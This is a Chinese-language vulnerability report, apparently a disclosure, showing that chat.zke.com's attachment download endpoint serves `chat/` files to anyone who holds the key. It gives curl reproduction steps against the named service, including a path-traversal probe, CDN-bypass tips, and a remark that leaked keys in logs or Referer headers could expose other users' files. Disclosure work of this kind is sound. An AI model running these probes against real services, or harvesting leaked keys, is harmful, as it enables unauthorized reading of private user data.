# zke.com 聊天附件对象存储下载端点：无对象级授权（仅前缀白名单）

## 结论

`GET https://chat.zke.com/api/storage/file?key=<key>` 的访问控制只到「前缀白名单」这一层：

| 前缀 | 匿名 GET | 说明 |
|---|---|---|
| `chat/` | **200** | 访客聊天附件，零凭据可读（本条） |
| `system/` `cms/` `public/` | 200 | 同族公共资源 |
| `team/` `ticket/` `upload/` | 403 `Forbidden: Invalid signature or not logged in` | 有签名/登录门 |

没有对象级授权：不校验会话、不校验属主，任何人拿到 key 就能读。

## 键结构

```
chat/YYYY/MM/<服务器毫秒时间戳>-<9位随机数字>-<原始文件名>
例: chat/2026/11/1795012806146-407399572-canary.png
```

URL 形态：`/api/storage/file?key=chat%2F2026%2F11%2F1795012806146-407399572-canary.png`

9 位随机段不可预测 ⇒ 不能盲猜枚举；影响面取决于附件 URL 是否外泄
（站外转发、Referer、网关/代理日志、聊天截图、客服导出）。

## 复现步骤

### 0) 前置

- 目标 chat 子域 443 可达。本机有系统代理/TUN 时一律 `--noproxy '*'`，
  必要时 `--resolve chat.zke.com:443:<源站IP>` 钉死源站（避免 CDN 挑战页造出假 200）。
- 需要一个自控访客会话（`sessionId` + `visitorToken`），仅用于**产生**自己的 canary 附件。
- 读取环节零凭据：不带 Cookie、不带 Authorization。

### 1) 端点存活基线

```bash
curl -sS --noproxy '*' -i \
  'https://chat.zke.com/api/storage/file?key=chat%2F2026%2F11%2F0000000000000-000000000-nope.png'
# → 404 File not found on server  ⇒ 端点活着，按 key 查对象
```

### 2) 上传自控 canary

```bash
curl -sS --noproxy '*' -X POST 'https://chat.zke.com/api/chat/upload' \
  -F 'file=@canary.png;type=image/png' \
  -F 'sessionId=<访客sessionId>' \
  -F 'visitorToken=<访客visitorToken>'
# → 200 {"url":"/api/storage/file?key=chat%2F2026%2F11%2F1795012806146-407399572-canary.png"}
```

### 3) 匿名下载（主判据）

```bash
curl -sS --noproxy '*' -D - -o got.bin \
  'https://chat.zke.com/api/storage/file?key=chat%2F2026%2F11%2F1795012806146-407399572-canary.png'
md5sum canary.png got.bin
# → HTTP/2 200, content-type: image/png, content-length: 70
# → 两个 md5 完全一致 ⇒ 下载侧无身份/属主校验
```

### 4) 前缀白名单与穿越对照

```bash
# 需签名前缀
curl -sS --noproxy '*' -i 'https://chat.zke.com/api/storage/file?key=team%2F2026%2F07%2F1700000000000-000000000-probe.png'
# → 403 Forbidden: Invalid signature or not logged in

# 穿越变体（%2F 编码的 .. 等 5 类）
curl -sS --noproxy '*' -i 'https://chat.zke.com/api/storage/file?key=public%2F..%2Fsystem%2F2026%2F07%2F1783589615284-724405999-x.mp3'
# → 403 Forbidden
```

### 5) 上传侧的会话门（反证下载无门）

```bash
curl -sS --noproxy '*' -X POST 'https://chat.zke.com/api/chat/upload' -F 'file=@canary.png;type=image/png'
# → {"error":"Unauthorized to upload"}
```

## 判定成立的条件（缺一不可）

1. canary key 的**匿名** GET 返回 200，且响应体 md5 与上传件一致；
2. 不存在键返回 404（排除「对任何 key 都回同一内容」的兜底/通配）；
3. team/ticket 前缀 403、穿越变体 403（排除路径穿越与私有桶）；
4. 上传侧不带会话被拒（说明差异来自下载侧缺授权，不是端点整体公开）。

## 失败时的常见原因

- 走 mitm / 系统代理拿到代理页或 CF 挑战页的假 200 → 必须 `--noproxy '*'` 或指定源站 IP + Host。
- key 未 URL 编码 / 被二次解码（`%2F` 直接上送，不要换成 `/`）。
- `sessionId` 与 `visitorToken` 不配对，上传返回 `Unauthorized to upload`。
- 直接去猜他人键：9 位随机段不可预测，必然 404；必须用自控 canary 自证授权缺失。

## 影响边界（如实登记）

- 已证实：**访问控制缺失**（chat/ 前缀匿名可读、无对象级校验）。
- 未证实：跨主体读取具体他人附件（未取得他人 key）。
- 因此定级 low；若能从日志/转发/Referer 拿到真实 key，则可升级为含 PII 附件的实际泄露。